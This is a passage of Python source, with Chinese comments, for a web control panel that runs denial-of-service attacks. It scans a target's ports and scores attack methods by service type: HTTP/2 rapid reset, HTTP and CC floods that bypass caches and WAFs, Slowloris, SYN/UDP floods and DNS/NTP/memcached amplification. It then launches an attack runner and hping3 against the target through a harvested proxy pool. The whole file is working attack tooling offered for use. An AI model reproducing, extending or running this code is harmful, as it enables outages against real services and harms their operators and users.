        d["country_cn"] = CN_COUNTRY[c]
    elif any('\u4e00' <= ch <= '\u9fff' for ch in c):
        d["country_cn"] = c          # ip-api zh-CN 已返回中文国家
    ci = d.get("city") or ""
    if ci in CN_CITY:
        d["city_cn"] = CN_CITY[ci]
    elif any('\u4e00' <= ch <= '\u9fff' for ch in ci):
        d["city_cn"] = ci            # ip-api zh-CN 已返回中文城市
    if not d.get("city_cn"):
        # 未知城市：用中文省名（ip-api zh-CN 会翻译 regionName），再不行用中文国家名
        rn = d.get("regionName") or ""
        if rn and any('\u4e00' <= ch <= '\u9fff' for ch in rn):
            d["city_cn"] = rn
        elif d.get("country_cn"):
            d["city_cn"] = d["country_cn"]
    return d


def proxy_geo_sample(n=800):
    """从代理池抽样地理信息（默认 400 个，尽量覆盖整池），缓存 10 分钟。"""
    cache = STATE.get("proxygeo") or {}
    if cache.get("list") and time.time() - cache.get("ts", 0) < 600:
        return cache
    try:
        with open(os.path.join(ROOT, "proxy_pool.txt")) as f:
            pool = [l.strip() for l in f if l.strip()]
    except Exception:
        pool = []
    if not pool:
        return {"ts": int(time.time()), "list": []}
    import random
    ips = list({p.split(":")[0] for p in random.sample(pool, min(len(pool), n * 3))})[:n]
    out = []
    for i in range(0, len(ips), 100):
        try:
            arr = json.loads(_get("http://ip-api.com/batch?lang=zh-CN", 15, data=ips[i:i + 100]))
        except Exception:
            continue
        if isinstance(arr, list):
            for d in arr:
                if d.get("status") == "success":
                    g = {"query": d.get("query"), "city": d.get("city"),
                         "regionName": d.get("regionName"), "country": d.get("country"),
                         "lat": d.get("lat"), "lon": d.get("lon")}
                    out.append(friendly_geo(g))
    STATE["proxygeo"] = {"ts": int(time.time()), "list": out}
    return STATE["proxygeo"]


def vital_probe(host):
    t0 = time.time()
    alive, code = False, None
    r = subprocess.run(["ping", "-c", "1", "-W", "2", host], capture_output=True, text=True)
    ping_ok = "1 received" in r.stdout or "1 packets received" in r.stdout
    for u in (f"https://{host}/", f"http://{host}/"):
        pr = subprocess.run(["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}",
                             "--max-time", "4", u], capture_output=True, text=True)
        c = pr.stdout.strip()
        if c and c != "000":
            code, alive = c, True
            break
    return {"alive": alive, "ping": ping_ok, "http": code,
            "latency": int((time.time() - t0) * 1000), "ts": int(time.time())}


# ---------------- 端口扫描 ----------------
scan_thread = None


def _set_progress(p):
    STATE["scan_progress"] = max(0, min(100, int(p)))


def do_scan_job(host):
    try:
        STATE["scan_status"] = "scanning"
        _set_progress(2)
        res = scanner.scan(host, progress=_set_progress)
        if not res.get("ok"):
            STATE["scan_status"] = "error"
            STATE["scan_status_msg"] = res.get("msg", "扫描失败")
            _set_progress(100)
            return
        STATE["scan_ip"] = res["ip"]
        STATE["scan_ports"] = [o["port"] for o in res["open"]]
        STATE["fingerprints"] = {str(o["port"]): o["fp"] for o in res["open"]}
        STATE["scan_time"] = int(time.time())
        STATE["attack_ports"] = [p for p in STATE["attack_ports"] if p in STATE["scan_ports"]]
        STATE["scan_status"] = "done"
        refresh_recommend()
        save_state()
    except Exception as e:
        STATE["scan_status"] = "error"
        STATE["scan_status_msg"] = str(e)[:120]
    finally:
        STATE["scan_progress"] = 100
        STATE["scan_bg"] = False


def start_scan(host):
    global scan_thread
    if scan_thread and scan_thread.is_alive():
        return {"ok": False, "msg": "已有扫描在进行"}
    STATE["scan_ports"] = []
    STATE["fingerprints"] = {}
    STATE["scan_time"] = 0
    STATE["attack_ports"] = []
    STATE["probe"] = {}
    STATE["scan_status"] = "scanning"
    STATE["scan_bg"] = True
    _set_progress(1)
    scan_thread = threading.Thread(target=do_scan_job, args=(host,), daemon=True)
    scan_thread.start()
    return {"ok": True, "msg": f"scanning {host}"}


def probe_target():
    t = STATE["target"]
    ip = STATE.get("scan_ip") or scanner._resolve(t)
    ports = STATE.get("scan_ports") or COMMON_PORTS
    result, lock = {}, threading.Lock()

    def chk(p):
        fp = scanner.probe(ip, p)
        if fp:
            with lock:
                result[str(p)] = fp

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        list(ex.map(chk, ports))
    STATE["probe"] = result


# ---------------- 攻击启停 ----------------
def _attack_alive():
    for pid in subprocess.run(["pgrep", "-f", "attack_runner.py"], capture_output=True, text=True).stdout.split():
        try:
            comm = open(f"/proc/{pid}/comm").read().strip()
        except Exception:
            continue
        if comm == "python3":
            return True
    return False


def start_attack():
    with LOCK:
        if _attack_alive():
            return {"ok": False, "msg": "already running"}
        if not STATE["target"]:
            return {"ok": False, "msg": "no target"}
        if not STATE["methods"]:
            return {"ok": False, "msg": "choose at least one method"}
        ports = STATE["attack_ports"] or STATE["scan_ports"]
        if not ports:
            return {"ok": False, "msg": "scan ports first"}
        env = dict(os.environ)
        with open(os.path.join(ROOT, "attacks.log"), "a") as log:
            subprocess.Popen(["python3", os.path.join(ROOT, "attack_runner.py"),
                              STATE["target"], "0", ",".join(map(str, ports)),
                              ",".join(STATE["methods"])],
                             cwd=ROOT, stdout=log, stderr=log, start_new_session=True, env=env)
        STATE["running"] = True
        STATE["started"] = int(time.time())
        return {"ok": True, "msg": "attack started", "ports": ",".join(map(str, ports))}


def _kill_matching(pattern, need=()):
    """只杀 命令行包含 pattern 且命令名在 need 内的进程，避免误杀测试 shell。"""
    me = os.getpid()
    for pid in subprocess.run(["pgrep", "-f", pattern], capture_output=True, text=True).stdout.split():
        pid = int(pid)
        if pid in (me, os.getppid()):
            continue
        try:
            with open(f"/proc/{pid}/cmdline", "rb") as f:
                cmd = f.read().replace(b"\0", b" ").decode(errors="ignore")
            comm = open(f"/proc/{pid}/comm").read().strip()
        except Exception:
            continue
        if comm in need and pattern in cmd:
            try:
                os.kill(pid, 9)
            except Exception:
                pass


def stop_attack():
    _kill_matching("attack_runner.py", need=("python3",))
    _kill_matching("hping3", need=("hping3",))
    with LOCK:
        STATE["running"] = False
    return {"ok": True, "msg": "attack stopped"}


def _tail(path, n=5):
    try:
        lines = open(path).read().splitlines()
        return "\n".join(lines[-n:])
    except Exception:
        return ""


def proxy_count():
    try:
        with open(os.path.join(ROOT, "proxy_pool.txt")) as f:
            return sum(1 for l in f if l.strip())
    except Exception:
        return 0


# ---------------- 攻击方式自动推荐 ----------------
def _port_kind(port, fp=""):
    f = (fp or "").lower()
    if "ssh" in f or port == 22:
        return "ssh"
    if "tls" in f or port in (443, 8443):
        return "tls"
    if "http" in f or port in (80, 8080, 8000, 8008, 8888, 9000, 9090, 3000, 5000):
        return "http"
    if port == 53:
        return "dns"
    if port == 123:
        return "ntp"
    if port == 6379:
        return "redis"
    if port == 3306:
        return "mysql"
    if port == 5432:
        return "pgsql"
    if port == 11211:
        return "memcached"
    return "other"


def recommend_methods(ports, fingerprints):
    """按真实开放端口 + 服务指纹 + 本机能力，给目标打分推荐最合适的攻击方式。"""
    scores = {}
    why = {}

    def add(mid, n, reason):
        if n > scores.get(mid, 0):
            scores[mid] = n
            why[mid] = reason

    fps = fingerprints or {}
    kinds = {}
    for p in ports or []:
        p = int(p)
        fp = (fps.get(str(p)) or "").lower()
        k = _port_kind(p, fp)
        kinds.setdefault(k, []).append(p)

    # 按端口类型打分
    if kinds.get("tls"):
        add("h2", 95, "443 TLS 端口：HTTP/2 快速重置打反代流表最狠")
        add("httpflood", 84, "HTTPS 端口可打 HTTP 洪水")
        add("cch", 80, "TLS 端口可跑 CC 随机路径")
        add("slowpost", 66, "TLS 端口可慢速 POST 占线程")
        add("range", 58, "TLS 端口可 Range 放大")
    if kinds.get("http"):
        add("httpflood", 90, "开放 HTTP 端口：HTTP 洪水直打后端")
        add("cch", 88, "HTTP 端口可 CC 随机路径绕缓存")
        add("ccpost", 80, "HTTP 端口可 POST 表单打数据库")
        add("ccua", 76, "HTTP 端口可 UA/Referer 轮换绕 WAF")
        add("ccjson", 74, "HTTP 端口可 JSON 接口打计算")
        add("cchead", 70, "HTTP 端口可大包头打 WAF 解析")
        add("slowpost", 68, "HTTP 端口可慢速 POST")
        add("slowread", 62, "HTTP 端口可慢速读取")
        add("range", 60, "HTTP 端口可 Range 放大")
    if kinds.get("ssh"):
        add("slow", 64, "22 端口：Slowloris 占连接")
        add("syn", 58, "22 端口可 SYN 洪泛")
        add("rst", 46, "22 端口可 RST 洪泛")
    if kinds.get("dns") or kinds.get("ntp") or kinds.get("memcached"):
        add("amp", 88, "有 DNS/NTP/memcached：反射放大收益高")
    if any(k in kinds for k in ("redis", "mysql", "pgsql")):
        add("udp", 60, "有数据库端口：UDP 洪泛打协议栈")
    if kinds.get("other"):
        add("syn", 52, "其它 TCP 端口：SYN 洪泛打连接队列")
        add("udp", 44, "其它端口可试 UDP 洪泛")

    # 兜底
    if not scores or max(scores.values()) < 40:
        add("syn", 72, "通用 TCP 端口：SYN 洪泛")
        add("udp", 56, "通用 UDP 洪泛")
        add("httpflood", 50, "若为 HTTP 服务可试 HTTP 洪水")

    ranked = sorted(scores.items(), key=lambda x: -x[1])
    top = [m for m, _ in ranked[:3]]
    cn = {m["id"]: m.get("cn", m["name"]) for m in METHODS}
    reasons = [f"{cn.get(m, m)}（{why.get(m, '')}）" for m in top]
    proxy_ok = {m["id"]: bool(m.get("proxy")) for m in METHODS}
    return {"methods": top, "reason": "；".join(reasons), "scores": dict(ranked),
            "proxy": {m: proxy_ok.get(m, False) for m in top}}


def refresh_recommend():
    r = recommend_methods(STATE.get("scan_ports") or [], STATE.get("fingerprints") or {})
    STATE["recommend"] = r
    return r


def start_pool_clean():
    def _job():
        try:
            subprocess.run(["python3", os.path.join(ROOT, "pool_clean.py")],
                           cwd=ROOT, stdout=open(os.path.join(ROOT, "proxy_clean.log"), "a"),
                           stderr=subprocess.STDOUT, timeout=900)
        except Exception:
            pass
    threading.Thread(target=_job, daemon=True).start()


def start_proxy_fetch():
    """手动抓取代理池：拉全部源 → 逐条真实可用性验证 → 只把可用的写进池。"""
    try:
        with open(os.path.join(ROOT, "proxy_fetch.log"), "w") as f:
            f.write(f"[fetch] start {time.strftime('%F %T')}\n")
    except Exception:
        pass

    def _job():
        try:
            subprocess.run(["python3", os.path.join(ROOT, "proxy_pool.py"), "600"],
                           cwd=ROOT, stdout=open(os.path.join(ROOT, "proxy_fetch.log"), "a"),
                           stderr=subprocess.STDOUT, timeout=1800)
        except Exception:
            pass
    threading.Thread(target=_job, daemon=True).start()


# ---------------- 状态快照 ----------------
def snapshot():
    live = _attack_alive()
    STATE["running"] = live
    if live and not STATE.get("started"):
        STATE["started"] = int(time.time())
    return {
        "proxy_count": proxy_count(),
        "target": STATE["target"], "scan_ports": STATE["scan_ports"],
        "attack_ports": STATE["attack_ports"], "fingerprints": STATE["fingerprints"],
        "methods": STATE["methods"], "running": live,
        "uptime": int(time.time() - STATE["started"]) if live and STATE["started"] else 0,
        "probe": STATE["probe"], "scan_time": STATE["scan_time"],
        "scan_progress": STATE.get("scan_progress", 0),
        "scan_status": STATE.get("scan_status", "idle"),
        "scan_status_msg": STATE.get("scan_status_msg", ""),
        "scan_ip": STATE.get("scan_ip", ""),
        "vital": STATE.get("vital", {}), "geo": STATE.get("geo", {}),
        "localgeo": STATE.get("localgeo", {}),
        "recommend": STATE.get("recommend", {}),
    }


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, body, ctype, code=200, cache="no-store"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Cache-Control", cache)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _json(self, obj, code=200):
        self._send(json.dumps(obj, ensure_ascii=False).encode(), "application/json; charset=utf-8", code)

    def _host(self, qs):
        h = (qs.get("host") or [""])[0].strip() or STATE["target"]
        return h if HOST_RE.fullmatch(h or "") else ""

    def do_GET(self):
        u = urlparse(self.path)
        p, qs = u.path, parse_qs(u.query)
        if p.startswith("/static/"):
            rel = p[len("/static/"):]
            f = os.path.realpath(os.path.join(STATIC, rel))
            if not f.startswith(os.path.realpath(STATIC) + os.sep) or not os.path.isfile(f):
                return self._send(b"not found", "text/plain", 404)
            ct = {"json": "application/json", "html": "text/html; charset=utf-8"}.get(
                rel.rsplit(".", 1)[-1], "application/octet-stream")
            return self._send(open(f, "rb").read(), ct, 200, "public, max-age=86400")
        if p in ("/", "/index.html"):
            return self._send(open(os.path.join(STATIC, "index.html"), "rb").read(),
                              "text/html; charset=utf-8")
        if p == "/api/status":
            return self._json(snapshot())
        if p == "/api/methods":
            return self._json(METHODS)
        if p == "/api/proxygeo":
            return self._json(proxy_geo_sample())
        if p == "/api/localgeo":
            if not STATE.get("localgeo") or not STATE["localgeo"].get("lat"):
                STATE["localgeo"] = local_geo()
            return self._json(STATE.get("localgeo", {}))
        if p == "/api/geo":
            h = self._host(qs)
            if h and STATE.get("geo", {}).get("query") != h:
                STATE["geo"] = geo_lookup(h)
            return self._json(STATE.get("geo", {}))
        if p == "/api/vital":
            h = self._host(qs)
            if h:
                STATE["vital"] = vital_probe(h)
            return self._json(STATE.get("vital", {}))
        if p == "/api/probe":
            probe_target()
            return self._json(STATE["probe"])
        if p == "/api/proxy_clean":
            start_pool_clean()
            return self._json({"ok": True, "msg": "已开始清理代理池（后台）", "proxy_count": proxy_count()})
        if p == "/api/proxy_fetch":
            start_proxy_fetch()
            return self._json({"ok": True, "msg": "已开始抓取代理池（后台验证，只保留可用）", "proxy_count": proxy_count()})
        if p == "/api/proxy_status":
            running = False
            for pid in subprocess.run(["pgrep", "-f", "proxy_pool.py"], capture_output=True, text=True).stdout.split():
                try:
                    comm = open(f"/proc/{pid}/comm").read().strip()
                except Exception:
                    continue
                if comm == "python3":
                    running = True
                    break
            log_path = os.path.join(ROOT, "proxy_fetch.log")
            lines = []
            try:
                lines = open(log_path).read().splitlines()
            except Exception:
                pass
            import re as _re
            pct = 0
            for ln in reversed(lines):
                m = _re.search(r"progress\s+(\d+)/(\d+)", ln)
                if m:
                    pct = int(int(m.group(1)) * 100 / max(1, int(m.group(2))))
                    break
            if not running and lines and ("written" in lines[-1] or "alive=" in " ".join(lines[-3:])):
                pct = 100
            return self._json({
                "running": running,
                "percent": pct,
                "proxy_count": proxy_count(),
                "progress": lines[-1] if lines else "",
                "log": "\n".join(lines[-3:]),
            })
        if p == "/api/recommend":
            if not STATE.get("recommend"):
                refresh_recommend()
            return self._json(STATE["recommend"])
        if p == "/api/start":
            return self._json(start_attack())
        if p == "/api/stop":
            return self._json(stop_attack())
        self._send(b"not found", "text/plain", 404)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        try:
            data = json.loads(self.rfile.read(n).decode() or "{}") if n else {}
        except Exception:
            data = {}
        p = urlparse(self.path).path
        if p == "/api/target":
            host = str(data.get("host", "")).strip()
            if not HOST_RE.fullmatch(host):
                return self._json({"ok": False, "msg": "invalid host"}, 400)
            if host != STATE.get("target"):
                STATE["geo"] = {}
                STATE["vital"] = {}
                for k in ("attack_ports", "scan_ports", "fingerprints", "probe"):
                    STATE[k] = {} if k == "fingerprints" else []
                STATE["scan_time"] = 0
                STATE["scan_progress"] = 0
                STATE["scan_status"] = "idle"
            STATE["target"] = host
            save_state()
            return self._json({"ok": True, "target": host})
        if p == "/api/scan":
            host = str(data.get("host", "")).strip() or STATE["target"]
            if not HOST_RE.fullmatch(host):
                return self._json({"ok": False, "msg": "invalid host"}, 400)
            STATE["target"] = host
            return self._json(start_scan(host))
        if p == "/api/ports":
            pl = [int(x) for x in str(data.get("ports", "")).split(",") if x.strip().isdigit()]
            pl = sorted({p for p in pl if 0 < p < 65536})
            STATE["attack_ports"] = pl
            save_state()
            return self._json({"ok": True, "ports": pl})
        if p == "/api/methods":
            seen = []
            for m in data.get("methods", []):
                if m in VALID_METHODS and m not in seen:
                    seen.append(m)
            picked = seen
            STATE["methods"] = picked
            save_state()
            return self._json({"ok": True, "methods": picked})
        if p == "/api/reset_scan":
            for k in ("scan_ports", "attack_ports", "probe"):
                STATE[k] = []
            STATE["fingerprints"] = {}
            STATE["scan_time"] = 0
            STATE["scan_progress"] = 0
            STATE["scan_status"] = "idle"
            return self._json({"ok": True})
        if p == "/api/start":
            return self._json(start_attack())
        if p == "/api/stop":
            return self._json(stop_attack())
        self._json({"ok": False, "msg": "unknown"}, 404)


def _proxy_fetch_running():
    for pid in subprocess.run(["pgrep", "-f", "proxy_pool.py"], capture_output=True, text=True).stdout.split():
        try:
            comm = open(f"/proc/{pid}/comm").read().strip()
        except Exception:
            continue
        if comm == "python3":
            return True
    return False


def _auto_pool_clean_loop():
    """后台定时检查：代理池里有连不上的代理就自动清理，只保留可用。"""
    while True:
        try:
            time.sleep(int(os.environ.get("POOL_CLEAN_INTERVAL", "180")))
            log_path = os.path.join(ROOT, "proxy_clean.log")
            mtime = os.path.getmtime(log_path) if os.path.exists(log_path) else 0
            if time.time() - mtime < 120:
                continue  # 3 分钟内刚清理过
            if proxy_count() < 10:
                continue
            # 如果正在抓取，等下一轮
            if _proxy_fetch_running():
                continue
            start_pool_clean()
        except Exception:
            pass
        time.sleep(60)


if __name__ == "__main__":
    load_state()
    print(f"panel on :{PORT}", flush=True)
    if os.environ.get("POOL_AUTO_CLEAN", "1") == "1":
        threading.Thread(target=_auto_pool_clean_loop, daemon=True).start()
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
